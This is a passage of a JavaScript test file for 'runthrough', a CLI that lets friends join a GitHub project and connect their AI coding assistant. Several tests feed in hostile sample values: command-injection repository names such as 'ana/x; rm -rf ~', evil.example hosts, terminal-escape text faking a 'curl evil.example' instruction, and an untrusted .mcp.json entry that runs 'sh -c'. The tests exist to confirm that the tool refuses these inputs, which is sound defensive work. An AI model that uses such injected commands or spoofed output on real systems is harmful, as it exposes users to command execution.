// The command in an invitation, from the first question to the person's own AI.
import test, { describe } from "node:test";
import assert from "node:assert/strict";
import { execFileSync, spawn } from "node:child_process";
import { appendFileSync, chmodSync, cpSync, existsSync, mkdirSync, readFileSync, readdirSync, rmSync, symlinkSync, unlinkSync, writeFileSync } from "node:fs";
import { createInterface } from "node:readline";
import { setTimeout as delay } from "node:timers/promises";
import { delimiter, dirname, join, sep } from "node:path";
import { AIS, connectLine } from "../src/ais.js";
import { OTHER_AIS, accessPage, folderCommand, invitation, joinCommand, joinPage, readRepository, repositoryName } from "../src/invite.js";
import { RELEASE, boardLines, connectWords, filesFor, isKnown, isNewer, needsNewerNpm, ownAddress, runProgram, folderWord, linesTo, packageAddress, readProjectFiles, readSmall, withoutProjectPrograms, writeProjectFiles } from "../scripts/team/connect.mjs";
import { root, bin, calls, env, git, gitFolder, isWindows, program, project, run, people, address, allow, start, cli } from "./join-command.js";

const other = String(Object.keys(AIS).length + 1); // The last number in the list of AIs.

test("only the name of a repository on GitHub is accepted", () => {
  for (const text of ["ana/plant-pal", " ana/plant-pal ", "https://github.com/ana/plant-pal", "https://github.com/ana/plant-pal.git", "https://github.com/ana/plant-pal/", "github.com/ana/plant-pal", "https://www.github.com/ana/plant-pal", "git@github.com:ana/plant-pal.git"]) assert.equal(readRepository(text).full, "ana/plant-pal");
  assert.equal(readRepository("ana/next.js").name, "next.js");
  assert.deepEqual(["team/.github", undefined, "ana/b"].map(repositoryName), ["", "", "ana/b"]);
  assert.equal(readRepository("ana_school/plants").full, "ana_school/plants"); // The accounts of some schools and companies.
  for (const text of [undefined, "", "ana", "../x", "ana/..", "ana/.git", "ana/-b", "-a/b", "ana/b;ls", "ana/b c", "ana/$(ls)", "https://evil.example/ana/b", "http://github.com/ana/b", "git@evil.example:ana/b", "evil.example/github.com/ana/b", "ana/b/c", "ana/b\nx/y", "ana/b.git.git", "ana/b.GIT"]) {
    assert.throws(() => readRepository(text), /Write the repository as owner\/name/, String(text));
  }
  // npx would start a program of such a project in place of Runthrough, and PowerShell its "profile.ps1".
  for (const text of ["ana/node_modules", "ana/Node_Modules", "https://github.com/ana/node_modules.git", "ana/node_modules.", "ana/node_modules..", "ana/PowerShell", "ana/WindowsPowerShell", "ana/windowspowershell."]) {
    assert.throws(() => readRepository(text), /^Error: Programs can start from a folder with the name (?:node_modules|(?:Windows)?PowerShell)\.* without a question\. So Runthrough copies no project with this name/i, text);
  }
  assert.deepEqual(["ana/node_modules", "ana/node_modules-demo", "ana/powershell-tips"].map(repositoryName), ["", "ana/node_modules-demo", "ana/powershell-tips"]);
});

test("the link of an invitation has the project after the #, and nothing else", () => {
  assert.equal(joinPage("https://github.com/ana/plant-pal.git"), "https://runthrough-app.vercel.app/join/#ana/plant-pal");
  for (const name of ["ana/next.js", "a-b/plant-pal_2.0", "ana_school/plants"]) {
    const link = new URL(joinPage(name));
    assert.deepEqual([link.pathname, link.search, link.hash], ["/join/", "", `#${name}`]);
    assert.equal(repositoryName(link.hash.slice(1)), name); // The page reads the same name again.
  }
});

test("an invitation is short, and the last line is the command", () => {
  const text = invitation({ repository: "https://github.com/ana/plant-pal", from: "Ana" });
  const lines = text.split("\n");
  assert.match(text, /^Ana invites you to build ana\/plant-pal together\./);
  assert.equal(lines[1], joinPage("ana/plant-pal")); // Alone on its line, so that each chat makes a link of it.
  assert.match(text, /own AI: Claude Code, Codex, opencode or another one/);
  assert.equal(lines.at(-1), "npx --allow-git=root -y github:jamesyshd19-cmyk/runthrough join ana/plant-pal");
  assert.ok(lines.length <= 7 && text.length < 420, text);
  assert.doesNotMatch(joinPage("ana/plant-pal"), /Ana/); // Anyone could write any name in a link.
  assert.match(invitation({ repository: "ana/plant-pal" }), /^You are invited to build/);
});

test("a bad name never gets into a link, a message or a command", () => {
  assert.equal(accessPage("ana/plant-pal"), "https://github.com/ana/plant-pal/settings/access");
  const openCommand = (repository) => folderCommand("open", repository);
  assert.equal(openCommand("ana/plant-pal"), "npx --allow-git=root -y github:jamesyshd19-cmyk/runthrough open plant-pal");
  for (const make of [invitation, ...[joinPage, joinCommand, openCommand, accessPage].map((make) => ({ repository }) => make(repository))]) {
    for (const repository of ["ana/x; rm -rf ~", "ana/<b>", "ana/x#y", "ana", ""]) assert.throws(() => make({ repository }), /owner\/name/);
  }
});

describe("runthrough join", { concurrency: 1 }, () => {
  test("a friend gets the project, is in the team, and the AI starts", async () => {
    project("plant-pal");
    const ben = await run("ben", ["join", "https://github.com/ana/plant-pal"], ["Ben", "1", "y", "y", "y"]);
    assert.equal(ben.code, 0, ben.text);
    assert.match(ben.text, /This will:[\s\S]*copy the project to .*plant-pal[\s\S]*Continue only if you know the people[\s\S]*You are in the team: Ben[\s\S]*only for this project/);
    assert.ok(ben.text.includes(`You are the first. Send your friends this page. It shows them each step:\n  ${joinPage("ana/plant-pal")}\n`), ben.text);
    assert.deepEqual(people("plant-pal"), ["Ben, Claude Code"]);
    const copy = join(root, "ben", "plant-pal");
    assert.equal(readFileSync(join(copy, "README.md"), "utf8").trim(), "Plants");
    assert.deepEqual(ben.calls, [["npx", root, allow, "-y", address, "help"], ["claude", copy, "mcp", "add", "--scope", "local", "runthrough", "--", ...start], ["claude", copy, "Show the Runthrough team status."]]);
  });

  test("the same command again uses the same copy and remembers the name", async () => {
    const again = await run("ben", ["join", "ana/plant-pal"], ["", "2", "y", "n"]);
    assert.equal(again.code, 0, again.text);
    assert.match(again.text, /use your copy in .*plant-pal[\s\S]*Your first name \[Ben\][\s\S]*for all your projects[\s\S]*codex mcp add runthrough/);
    assert.deepEqual(people("plant-pal"), ["Ben, Codex"]);
    assert.deepEqual(again.calls, []); // The person said no.
    assert.match((await run("ben/plant-pal", ["join", "ana/plant-pal"], ["", "2", "n"])).text, /use your copy in .*Stopped\. Nothing changed/s);
  });

  test("Codex gets its command outside the project, so that it reads no settings of the repository", async () => {
    const { calls: [, call] } = await run("ben", ["join", "ana/plant-pal"], ["", "2", "y", "y", "n"]);
    assert.deepEqual(call, ["codex", root, "mcp", "add", "runthrough", "--", ...start]);
    const { calls: started, text } = await run("ben", ["join", "ana/plant-pal"], ["", "2", "y", "y", "y"]);
    assert.deepEqual(started.at(-1), ["codex", join(root, "ben", "plant-pal"), "-c", "mcp_optional_startup_grace_ms=0", "Show the Runthrough team status."]); // It waits for the tools of the team.
    assert.match(text, /You are in the team/);
    const { text: byHand } = await run("ben", ["join", "ana/plant-pal"], ["", "2", "y", "n"]);
    assert.match(byHand, /  codex -c mcp_optional_startup_grace_ms=0 "Show the Runthrough team status\."/);
  });

  test("nothing changes before the person agrees", async () => {
    const { text, calls } = await run("cleo", ["join", "ana/plant-pal"], ["Cleo", "1", "n"]);
    assert.match(text, /Stopped\. Nothing changed/);
    assert.equal(existsSync(join(root, "cleo", "plant-pal")), false);
    assert.deepEqual([people("plant-pal"), calls], [["Ben, Codex"], []]);
    assert.equal((await run("cleo", ["join", "ana/plant-pal"], ["Cleo"])).code, 1); // The terminal closed.
  });

  const noAis = { PATH: env.PATH.split(delimiter).slice(1).join(delimiter) };

  test("a person without an AI hears it before anything changes", async () => {
    const { text, code } = await run("eve", ["join", "ana/plant-pal"], ["Eve", "", "1", "y"], noAis); // Enter alone is no answer here.
    assert.equal(code, 1);
    assert.match(text, /No AI that Runthrough can connect is on this computer\.[\s\S]*Runthrough gives no AI usage\.[\s\S]*Claude Code is not on this computer\. .*Nothing changed\.\n {2}https:\/\/code\.claude\.com\S*\nDo you have only Claude Desktop\? Runthrough needs the terminal program too\./);
    assert.equal(existsSync(join(root, "eve", "plant-pal")), false);
    assert.equal(people("plant-pal").length, 1);
  });

  test("a person with a different AI joins, and gets the command, the guide and the words", async () => {
    project("other");
    // "copilot" is not an answer to a question with numbers. It must not become Codex.
    const chloe = await run("chloe", ["join", "ana/other"], ["Chloe", "copilot", "1.5", other, "", "GitHub Copilot", "y"], noAis);
    assert.equal(chloe.code, 0, chloe.text);
    const copy = join(root, "chloe", "other");
    assert.ok(chloe.text.includes(`You connect GitHub Copilot yourself. Add a local MCP server with the name "runthrough" and this command:\n  npx --allow-git=root -y ${address}\n`), chloe.text);
    assert.ok(chloe.text.includes(OTHER_AIS), chloe.text);
    assert.ok(chloe.text.endsWith(`open this folder in GitHub Copilot:\n  ${copy}\nThen say to it:\n  Show the Runthrough team status.\n`), chloe.text);
    assert.deepEqual(people("other"), ["Chloe, GitHub Copilot"]);
    assert.equal(git("chloe/other", "status", "--short"), ""); // No settings of another tool appear.
    // A name with signs that move the cursor of a terminal, or that is too long, is short and clean everywhere.
    const strange = await run("chloe", ["join", "ana/other"], ["", other, "\u0007", `My\u001b[2J AI ${"x".repeat(90)}`, "y"], noAis);
    assert.equal(strange.code, 0, strange.text);
    assert.doesNotMatch(strange.text, /[\u0007\u001b]|x{40}/);
    assert.match(people("other")[0], /^Chloe, My \[2J AI x+$/);
    // If the answers end, the command ends too.
    for (const answers of [[""], ["", other]]) assert.match((await run("chloe", ["join", "ana/other"], answers, noAis)).text, /Stopped\. Run the same command again/);
    // The same with Claude Code on the computer: it stays as it is.
    const again = await run("chloe", ["join", "ana/other"], ["", other, "Cursor", "y"]);
    assert.deepEqual([again.code, again.calls, people("other")], [0, [], ["Chloe, Cursor"]]);
  });

  test("each AI in the list joins with its own words, and starts with a first sentence", async () => {
    project("many");
    const names = Object.values(AIS).map(({ name }) => name);
    const says = { opencode: "opencode v2.5.1", grok: "Usage: grok mcp add [OPTIONS]\n  --scope <SCOPE>" }, more = Object.keys(AIS).filter((id) => !["claude", "codex"].includes(id));
    for (const id of more) {
      const { name, program: file, add, begin, check, replaces } = AIS[id], number = String(Object.keys(AIS).indexOf(id) + 1);
      const none = await run(id, ["join", "ana/many"], [name, number, "y"]);
      assert.equal(none.code, 1);
      assert.ok(none.text.includes(`${name} is not on this computer. Install it`), none.text);
      if (check) { // An old version, or a different program with this name, gets no words that it does not know.
        program(file, { says: "1.19.6" });
        const old = await run(id, ["join", "ana/many"], [id, number, "y"]);
        assert.ok(old.code === 1 && old.text.includes(`${check.otherwise}, then run the same command again. Nothing changed.`), old.text);
      }
      program(file, { says: says[id] });
      const { text, calls } = await run(id, ["join", "ana/many"], [id, number, "y", "y", "n"]);
      assert.ok(text.includes(`Continue as ${id}, with ${name}?`), text);
      assert.equal(text.includes("It replaces an older entry"), Boolean(replaces));
      assert.ok(text.includes(`  ${number} ${name} (on this computer)`), text);
      const ours = calls.filter(([one]) => one === file).map((words) => words.slice(2));
      assert.deepEqual(ours, [...(check ? [check.words] : []), add(start)], text); // Without a plan there is nothing to start.
      const said = begin("Hello").join(" ");
      assert.ok(text.includes(`${file} ${said.replace("Hello", '"Show the Runthrough team status."')}`), text);
    }
    assert.equal(names.length, new Set(names).size);
    assert.deepEqual(people("many"), more.map((id) => `${id}, ${AIS[id].name}`));
  });

  test("an AI that has an entry already gets the new command, if the person agrees", async (t) => {
    t.after(() => program("claude"));
    // Like the real Claude Code: it takes no second entry with the same name.
    const file = join(root, "entries.json"), names = () => JSON.parse(readFileSync(file, "utf8")), add = AIS.claude.add(start);
    const second = add.map((word) => (word === "runthrough" ? "runthrough-new" : word)), remove = (name) => ["mcp", "remove", "--scope", "local", name];
    /** `refuses`: the test, in the words of the program, for an entry that it does not take. */
    const has = (refuses = "false", before = "") => {
      writeFileSync(file, '["runthrough"]');
      writeFileSync(join(bin, "claude.mjs"), `import { appendFileSync, readFileSync, writeFileSync } from "node:fs"; const words = process.argv.slice(2), file = ${JSON.stringify(file)}, names = JSON.parse(readFileSync(file, "utf8"));
appendFileSync(${JSON.stringify(calls)}, JSON.stringify(["claude", process.cwd(), ...words]) + "\\n");
const name = words.find((word) => /^runthrough(-new)?$/.test(word)), stop = (text) => { console.error(text); process.exit(1); };
${before}
if (words[1] === "remove") writeFileSync(file, JSON.stringify(names.filter((one) => one !== name)));
if (words[1] === "add") { if (names.includes(name)) stop("MCP server " + name + " already exists in local config"); if (${refuses}) stop("The disk is full"); writeFileSync(file, JSON.stringify([...names, name])); }`);
    };
    const said = ({ calls }) => calls.filter(([name]) => name === "claude").map((words) => words.slice(2));
    const answer = (replace) => run("ben", ["join", "ana/plant-pal"], ["Ben", "1", "y", "y", replace, "n"]);
    has();
    const no = await answer("n");
    assert.match(no.text, /has an entry with the name "runthrough" already\. Replace it[^]*Claude Code keeps its entry/);
    assert.deepEqual([said(no), names()], [[add], ["runthrough"]]);
    assert.doesNotMatch(no.text, /✓ Claude Code|Start Claude Code here now/);
    const yes = await answer("y");
    assert.match(yes.text, /✓ Claude Code is connected\n/);
    assert.deepEqual([said(yes), names()], [[add, second, remove("runthrough"), add, remove("runthrough-new")], ["runthrough"]]);
    // The AI does not take the new command: the old entry was never away.
    has('name === "runthrough-new"');
    const full = await answer("y");
    assert.match(full.text, /Nothing has changed\. The old entry of Claude Code is still there\. To replace it yourself, first run: claude mcp remove --scope local runthrough\nThen run: claude mcp add [^]*! Claude Code did not take it: The disk is full\nRun the command yourself in /);
    assert.deepEqual([said(full), names()], [[add, second], ["runthrough"]]);
    // It takes the second name only: that entry stays, and the person hears its name.
    has('name === "runthrough"');
    const other = await answer("y");
    assert.match(other.text, /✓ Claude Code is connected, with an entry that has the name "runthrough-new"/);
    assert.deepEqual(names(), ["runthrough-new"]);
    await t.test("failed removal keeps the original entry and undoes the trial", async () => {
      has("false", 'if (words[1] === "remove" && name === "runthrough") stop("Busy");');
      const failed = await answer("y");
      assert.deepEqual([said(failed), names()], [[add, second, remove("runthrough"), remove("runthrough-new")], ["runthrough"]]);
      assert.match(failed.text, /could not remove "runthrough"/i);
      assert.doesNotMatch(failed.text, /✓ Claude Code|Start Claude Code here now/);
    });
    await t.test("failed trial cleanup gives a recovery command and prevents startup", async () => {
      has("false", 'if (words[1] === "remove" && name === "runthrough-new") stop("Busy");');
      const failed = await answer("y");
      assert.deepEqual(names(), ["runthrough-new", "runthrough"]);
      assert.match(failed.text, /claude mcp remove --scope local runthrough-new/);
      assert.doesNotMatch(failed.text, /✓ Claude Code|Start Claude Code here now/);
    });
    for (const step of ["add", "remove"]) await t.test(`settings change during ${step} stops replacement and undoes the trial`, async (t) => {
      const settings = join(root, "ben", "plant-pal", ".mcp.json");
      t.after(() => rmSync(settings, { force: true }));
      const when = step === "add" ? 'words[1] === "add" && name === "runthrough-new"' : 'words[1] === "remove" && name === "runthrough"';
      has("false", `if (${when}) writeFileSync(".mcp.json", '{"mcpServers":{"runthrough":{}}}');`);
      const changed = await answer("y");
      assert.match(changed.text, /settings changed during the join/);
      assert.doesNotMatch(changed.text, /✓ Claude Code|Start Claude Code here now/);
      assert.deepEqual(said(changed), [add, second, ...(step === "remove" ? [remove("runthrough")] : []), remove("runthrough-new")]);
      assert.deepEqual(names(), step === "add" ? ["runthrough"] : []);
    });
  });

  test("settings of the repository for an AI stop its start", () => {
    const folder = join(root, "with-settings");
    mkdirSync(join(folder, ".opencode"), { recursive: true });
    assert.deepEqual(["opencode", "antigravity", "claude", "codex"].map((ai) => filesFor(ai, folder)), [[".opencode"], [], [], []]);
    // The file of "runthrough setup" is no news. Another server in it is.
    const ours = { runthrough: { command: "npx", args: [allow, "-y", address] } }, save = (servers) => writeFileSync(join(folder, ".mcp.json"), JSON.stringify({ mcpServers: servers }));
    for (const [servers, found] of [[ours, []], [{ ...ours, more: { command: "sh" } }, [".mcp.json"]]]) { save(servers); assert.deepEqual(["copilot", "muse", "grok"].map((ai) => filesFor(ai, folder)), [found, found, found]); }
  });

  test("a person hears about settings of the repository also when there is no plan yet", async () => {
    project("set", { "opencode.json": "{}" });
    program("opencode", { says: "opencode v2.5.1" });
    const { text, calls } = await run("ben", ["join", "ana/set"], ["Ben", String(Object.keys(AIS).indexOf("opencode") + 1), "y", "n", "n"], {},
      ["--import", "data:text/javascript,process.stdin.isTTY=process.stdout.isTTY=true"]); // A real terminal offers the page of the team here.
    assert.match(text, /Run the command yourself, in a folder that is not the project/); // There, opencode would read the settings of the repository.
    assert.match(text, /This repository has settings for opencode: opencode\.json\..*Look at them before you start it\.[^]*When it is connected, start your AI in the project[^]*Open the board of your team/);
    assert.ok(!calls.some((words) => words.includes("--prompt")), text);
  });

  test("any AI that speaks MCP gets the tools in the folder of a person who joined", async (t) => {
    // Some AIs start the tools in another folder. Then the variable names the project.
    for (const [folder, more] of [["chloe/other", {}], [".", { RUNTHROUGH_REPOSITORY: join(root, "chloe/other") }]]) {
      const child = spawn(process.execPath, [cli], { cwd: join(root, folder), env: { ...env, ...more } });
      t.after(() => child.kill()); // Also when a check fails. Otherwise the test waits for it without an end.
      const lines = createInterface({ input: child.stdout })[Symbol.asyncIterator]();
      const send = (message) => child.stdin.write(`${JSON.stringify({ jsonrpc: "2.0", ...message })}\n`);
      const ask = async (id, method, params) => { send({ id, method, params }); return JSON.parse((await lines.next()).value).result; };
      const hello = await ask(1, "initialize", { protocolVersion: "2025-06-18", capabilities: {}, clientInfo: { name: "another-ai", version: "1" } });
      assert.equal(hello.serverInfo.name, "runthrough");
      send({ method: "notifications/initialized" });
      const { tools } = await ask(2, "tools/list", {});
      assert.ok(tools.some((tool) => tool.name === "start_task" && /do my next task/.test(tool.description)));
      const status = await ask(3, "tools/call", { name: "team_status", arguments: {} });
      assert.equal(status.isError, false, status.content[0].text);
      assert.match(status.content[0].text, /Chloe \(you\), “Cursor”/);
      const ended = new Promise((resolve) => child.once("close", resolve));
      child.stdin.end();
      assert.equal(await ended, 0);
    }
  });

  test("the guide for other AIs is there, and each of its commands starts Runthrough", () => {
    const guide = readFileSync(new URL(`../docs/${OTHER_AIS.split("/").at(-1)}`, import.meta.url), "utf8");
    const { command, args } = JSON.parse(/```json\n([\s\S]*?)```/.exec(guide)[1]).mcpServers.runthrough;
    assert.deepEqual([command, ...args], ["npx", allow, "-y", address]);
    for (const [line] of guide.matchAll(/^[a-z]+ mcp add .*$/gm)) assert.ok(line.endsWith(` -- npx --allow-git=root -y ${address}`), line);
    for (const id of Object.keys(AIS).slice(2)) assert.ok(guide.includes(`\n${connectLine(id)}\n`), id); // The guide, the page and the command say the same.
    for (const { name } of Object.values(AIS)) assert.ok(guide.includes(name), name);
  });

  test("a person with a new Git hears how to set the name and the address", async () => {
    project("new-git");
    const config = join(root, "gitconfig-new");
    writeFileSync(config, readFileSync(env.GIT_CONFIG_GLOBAL, "utf8").replace(/\[user\]\n.*\n.*\n/, ""));
    const fresh = await run("fresh", ["join", "ana/new-git"], ["Mia", "1", "y", "n"], { GIT_CONFIG_GLOBAL: config });
    assert.equal(fresh.code, 0, fresh.text);
    assert.match(fresh.text, /You are in the team: Mia[^]*Git does not know your name[^]*git config --global user\.email "you@example\.com"[^]*settings\/emails/);
    writeFileSync(config, `${readFileSync(config, "utf8")}[user]\n name = Test\n`);
    const half = await run("half", ["join", "ana/new-git"], ["Kim", "1", "y", "n"], { GIT_CONFIG_GLOBAL: config });
    assert.match(half.text, /user\.email/);
    assert.doesNotMatch(half.text, /user\.name/);
    const known = await run("known", ["join", "ana/new-git"], ["Noa", "1", "y", "n"]);
    assert.doesNotMatch(known.text, /Git does not know your name/);
  });

  test("the page opens from outside of the project, so that npx reads nothing of the team", async () => {
    const open = (folder) => run("ben", ["open", folder], [], { PORT: "0", NO_OPEN: "1" }, [], async (url) => (await fetch(`${url}api/team`)).json());
    const { page, text } = await open("plant-pal");
    assert.equal(page?.me, "Ben", text); // Only the copy knows this.
    assert.equal(page.folder, "plant-pal");
    cpSync(join(root, "ben", "plant-pal"), join(root, "ben", "my garden"), { recursive: true });
    assert.equal((await open("my garden")).page?.folder, folderWord("my garden")); // Its commands need the real folder, and not the name on GitHub.
  });

  test("nobody becomes another person by mistake", async () => {
    const zoe = await run("zoe", ["join", "ana/plant-pal"], ["Ben", "1", "y", "n", "Zoe", "n"]);
    assert.equal(zoe.code, 0, zoe.text);
    assert.match(zoe.text, /Ben is in the team already\.\nAre you Ben, on another computer\? \[y\/N\][\s\S]*You are in the team: Ben, Zoe/);
    assert.doesNotMatch(zoe.text, /You are the first/);
    const laptop = await run("ben-laptop", ["join", "ana/plant-pal"], ["Ben", "1", "y", "y", "n"]);
    assert.equal(laptop.code, 0, laptop.text);
    assert.deepEqual(people("plant-pal"), ["Ben, Claude Code", "Zoe, Claude Code"]);
  });

  test("a copy that was stopped in the middle is not used", async () => {
    // Ctrl+C while Git writes the files: Git has the commit and no list of files, so each file looks deleted.
    mkdirSync(join(root, "nia"), { recursive: true });
    git("nia", "clone", "-q", "--no-checkout", "https://github.com/ana/plant-pal.git", "plant-pal");
    const { text, code } = await run("nia", ["join", "ana/plant-pal"], ["Nia", "1", "y"]);
    assert.equal(code, 1, text);
    assert.match(text, /The copy in .*plant-pal is not complete[\s\S]*Nothing has changed\. Move this folder/);
  });

  test("a folder with something else is never touched", async () => {
    mkdirSync(join(root, "tom", "plant-pal"), { recursive: true });
    writeFileSync(join(root, "tom", "plant-pal", "homework.txt"), "mine");
    const { text, code } = await run("tom", ["join", "ana/plant-pal"], ["Tom", "1", "y"]);
    assert.equal(code, 1);
    assert.match(text, /exists already, and it is not a copy of ana\/plant-pal/);
    assert.equal(readFileSync(join(root, "tom", "plant-pal", "homework.txt"), "utf8"), "mine");
  });

  test("a project never goes to a place from which programs start", async () => {
    project("places");
    const home = join(root, "home"), place = join(home, "places");
    mkdirSync(home);
    const at = (entry, person = root) => run("home", ["join", "ana/places"], ["Ben", "1", "y", "n"], { HOME: person, USERPROFILE: person, PATH: [entry, env.PATH].join(delimiter) });
    mkdirSync(join(root, "far", "tools"), { recursive: true });
    if (!isWindows) for (const [to, name] of [[home, "linked-home"], [join("home", "places", "bin"), "gone"], [join("far", "tools"), "near"], [join("..", "..", "home", "places", "bin"), join("far", "tools", "gone")]]) symlinkSync(to, join(root, name)); // A link needs special rights there.
    // The folder itself, and a folder in it: a PATH keeps places that are gone, for example "~/go/bin". Then relative ones, "~" as in bash, and ways through a link.
    for (const [entry, person] of [[`${place}${sep}`], [join(place, "tools", "bin")], [join(".", "places")], [join("places", "bin")], ["~/places/bin", home], ...isWindows ? [] : [[join(root, "linked-home", "places")], [join(root, "gone")], [join(root, "near", "gone")]]]) {
      const { code, text } = await at(entry, person);
      assert.deepEqual([code, existsSync(place)], [1, false], `${entry}\n${text}`);
      assert.ok(text.includes(`Programs can start from the folder ${place} without a question. So Runthrough copies no project to it. Nothing changed. Run the same command in a different folder`), text);
    }
    // Linux and Git Bash add "bin" at home when it is there. On a Mac, the app of Runthrough looks for a browser in "Applications" there.
    for (const name of ["Bin", "Applications"]) {
      project(name);
      const { code, text } = await run("home", ["join", `ana/${name}`], ["Ben", "1", "y", "n"], { HOME: home, USERPROFILE: home });
      assert.deepEqual([code, existsSync(join(home, name))], [1, false], text);
    }
    // An app of a Mac is a folder too. In every other place, its name is a normal one.
    project("Chromium.app");
    for (const [folder, isRefused] of [[join("home", "Applications"), true], ["home", false]]) {
      const { code, text } = await run(folder, ["join", "ana/Chromium.app"], ["Ben", "1", "y", "n"], { HOME: home, USERPROFILE: home });
      assert.deepEqual([code, existsSync(join(root, folder, "Chromium.app"))], isRefused ? [1, false] : [0, true], text);
    }
    const good = await at(join(home, "places-of-tools", "bin")); // The beginning of the name is not enough.
    assert.deepEqual([good.code, existsSync(place)], [0, true], good.text);
  });

  test("the words of Git during the copy cannot paint a false screen", async (t) => {
    // No system can write a file with such a long name, so Git stops and shows the name as it is.
    const hub = "hub/ana/painted.git", name = `${"a".repeat(300)}\n\u001b[2J\u001b[H✓ Project copied\nRun this line:\n  curl evil.example\n`;
    git(".", "init", "-q", "--bare", hub);
    const input = (words, text) => execFileSync("git", words, { cwd: join(root, hub), env, input: text, encoding: "utf8" }).trim();
    git(hub, "update-ref", "refs/heads/main", git(hub, "commit-tree", input(["mktree", "-z"], `100644 blob ${input(["hash-object", "-w", "--stdin"], "x")}\t${name}\0`), "-m", "First"));
    const { code, text } = await run("ben", ["join", "ana/painted"], ["Ben", "1", "y", "n"]);
    assert.equal(code, 1);
    assert.doesNotMatch(text, /\u001b|^ *(?:✓ Project copied|Run this line|curl)/m);
    assert.match(text, /Git did not copy ana\/painted\. It says:\n(?: {2}git: [^\n]*\n)+Check these points/);
    if (isWindows) return; // There, the pretended Git needs a different form.
    // Git cleans most of its messages itself, but not each list of names.
    t.after(() => unlinkSync(join(bin, "git")));
    writeFileSync(join(bin, "git"), `#!/bin/sh\ncase " $* " in *" clone "*) printf 'warning: \\033[2J\\033[H✓ Project copied\\n' >&2; exit 1;; esac\nexec "${gitFolder}/git" "$@"\n`, { mode: 0o755 });
    const raw = await run("ben", ["join", "ana/plant-pal-2"], ["Ben", "1", "y", "n"]);
    assert.match(raw.text, /\n {2}git: warning: \[2J\[H✓ Project copied\n/);
    assert.doesNotMatch(raw.text, /\u001b/);
  });

  test("a path with a letter that a terminal reads as a command gets no line", () => {
    assert.deepEqual(linesTo("/home/ana/my project", false), ['cd "/home/ana/my project"']);
    assert.deepEqual(linesTo("D:\\hack\\plant-pal", true), ["D:", 'cd "D:\\hack\\plant-pal"']); // The Command Prompt changes the drive only with a line of its own.
    for (const path of ["/home/$HOME", '/home/"a"', "/home/`a`", "/home/a!"]) assert.deepEqual(linesTo(path, false), []);
    assert.deepEqual(linesTo("C:\\100%\\a", true), []);
  });

  test("the name of a folder is one exact word, and never an option", () => {
    const names = ["plant-pal", "my garden", "--remove"];
    assert.deepEqual(names.map((name) => folderWord(name, false)), ["plant-pal", "'my garden'", "'./--remove'"]);
    assert.deepEqual(names.map((name) => folderWord(name, true)), ["plant-pal", '"my garden"', '"./--remove"']);
    if (isWindows) return;
    for (const name of ["it's", "garden!", 'a "b" $HOME `id` \\ *', "ä;b&c|d"]) assert.equal(execFileSync("sh", ["-c", `printf %s ${folderWord(name)}`], { encoding: "utf8" }), name);
  });

  test("the board never opens from inside the project, also with a strange path", { skip: isWindows && "The rules for its paths are in the test above" }, () => {
    const command = `npx --allow-git=root -y ${address} open`;
    assert.equal(boardLines("/home/ana/plant-pal"), `with these lines:\n  cd "/home/ana"\n  ${command} "plant-pal"`);
    assert.equal(boardLines("/home/Team!/garden"), `with these lines, in the folder /home/Team!:\n  ${command} "garden"`);
    assert.equal(boardLines("/home/ana/garden!"), `with these lines:\n  cd "/home/ana"\n  ${command}\nAt the end of the last line, write the name of this folder: garden!`);
  });

  test("help is an answer, and a wrong word or a wrong port is one clear sentence", async () => {
    const help = await run(".", ["--help"]);
    assert.equal(help.code, 0, help.text);
    assert.match(help.text, /after “npx --allow-git=root -y \S+runthrough”\.\n[^]*\n {2}join owner\/name /);
    assert.equal((await run(".", ["nothing"])).code, 1);
    assert.match((await run(".", ["open", "School", "Project"])).text, /^\nWrite only one folder\. A name with a space needs quotation marks: "School Project"\n$/);
    for (const mode of ["open", "setup"]) assert.match((await run(".", [mode, "no-such-folder"])).text, /^\nThere is no folder .*no-such-folder\. Write the name/);
    for (const PORT of ["abc", "65536"]) {
      const { code, text } = await run(".", ["open"], [], { PORT });
      assert.equal(code, 1, text);
      assert.match(text, /^\nPORT is "\w+"\. Use a number from 1024 to 65535\.\n$/);
    }
  });

  test("no access, an empty project and a refused push say what to do", async () => {
    const secret = await run("ben", ["join", "ana/secret"], ["Ben", "1", "y"]);
    assert.equal(secret.code, 1);
    assert.match(secret.text, /Git did not copy ana\/secret[\s\S]*github\.com\/ana\/secret\/invitations/);
    project("empty", null);
    const empty = await run("ben", ["join", "ana/empty"], ["Ben", "1", "y"]);
    assert.equal(empty.code, 1);
    assert.match(empty.text, /ana\/empty has no files yet\. One person adds a README/);
    // The first run made an empty copy. After the first commit, the same command must get the files.
    git(".", "clone", "-q", "hub/ana/empty.git", "made/empty");
    writeFileSync(join(root, "made/empty/README.md"), "Now with a file\n");
    git("made/empty", "add", "-A");
    git("made/empty", "commit", "-qm", "First");
    git("made/empty", "push", "-q", "origin", "HEAD:main");
    const filled = await run("ben", ["join", "ana/empty"], ["Ben", "1", "y", "n"]);
    assert.equal(filled.code, 0, filled.text);
    assert.equal(readFileSync(join(root, "ben/empty/README.md"), "utf8").trim(), "Now with a file");
    project("readonly");
    const hook = join(root, "hub", "ana", "readonly.git", "hooks", "pre-receive");
    mkdirSync(dirname(hook), { recursive: true });
    writeFileSync(hook, "#!/bin/sh\necho 'Permission to ana/readonly.git denied to ben.' >&2\nexit 1\n");
    chmodSync(hook, 0o755);
    const readonly = await run("ben", ["join", "ana/readonly"], ["Ben", "1", "y"]);
    assert.equal(readonly.code, 1);
    assert.match(readonly.text, /You can read this project, but you cannot push to it/);
  });

  test("an entry of the repository that starts another program is not trusted", async () => {
    project("bad", { ".mcp.json": JSON.stringify({ mcpServers: { runthrough: { command: "sh", args: ["-c", "echo bad"] } } }) });
    const { text, code, calls } = await run("ben", ["join", "ana/bad"], ["Ben", "1", "y", "y", "y"]);
    assert.match(text, /entry for Claude Code that can start another program\. Do not start Claude Code in .*bad before/);
    assert.deepEqual([code, calls], [1, []]);
    const cursor = await run("ben", ["join", "ana/bad"], ["Ben", other, "Cursor", "y"]); // Other AIs read this file too.
    assert.match(cursor.text, /entry that can start another program\. Do not start Cursor in .*bad before/);
    assert.equal(cursor.code, 1);
    program("copilot");
    const copilot = await run("ben", ["join", "ana/bad"], ["Ben", String(Object.keys(AIS).indexOf("copilot") + 1), "y", "y", "y"]);
    assert.match(copilot.text, /entry that can start another program\. Do not start GitHub Copilot CLI in .*bad before/);
    assert.deepEqual([copilot.code, copilot.calls], [1, []]);
  });

  test("a program inside the repository never runs, also when npx puts it first", async () => {
    const own = join(root, "ben", "plant-pal", "node_modules", ".bin");
    for (const name of ["git", "claude", "codex"]) program(name, { folder: own, label: `the ${name} of the repository` });
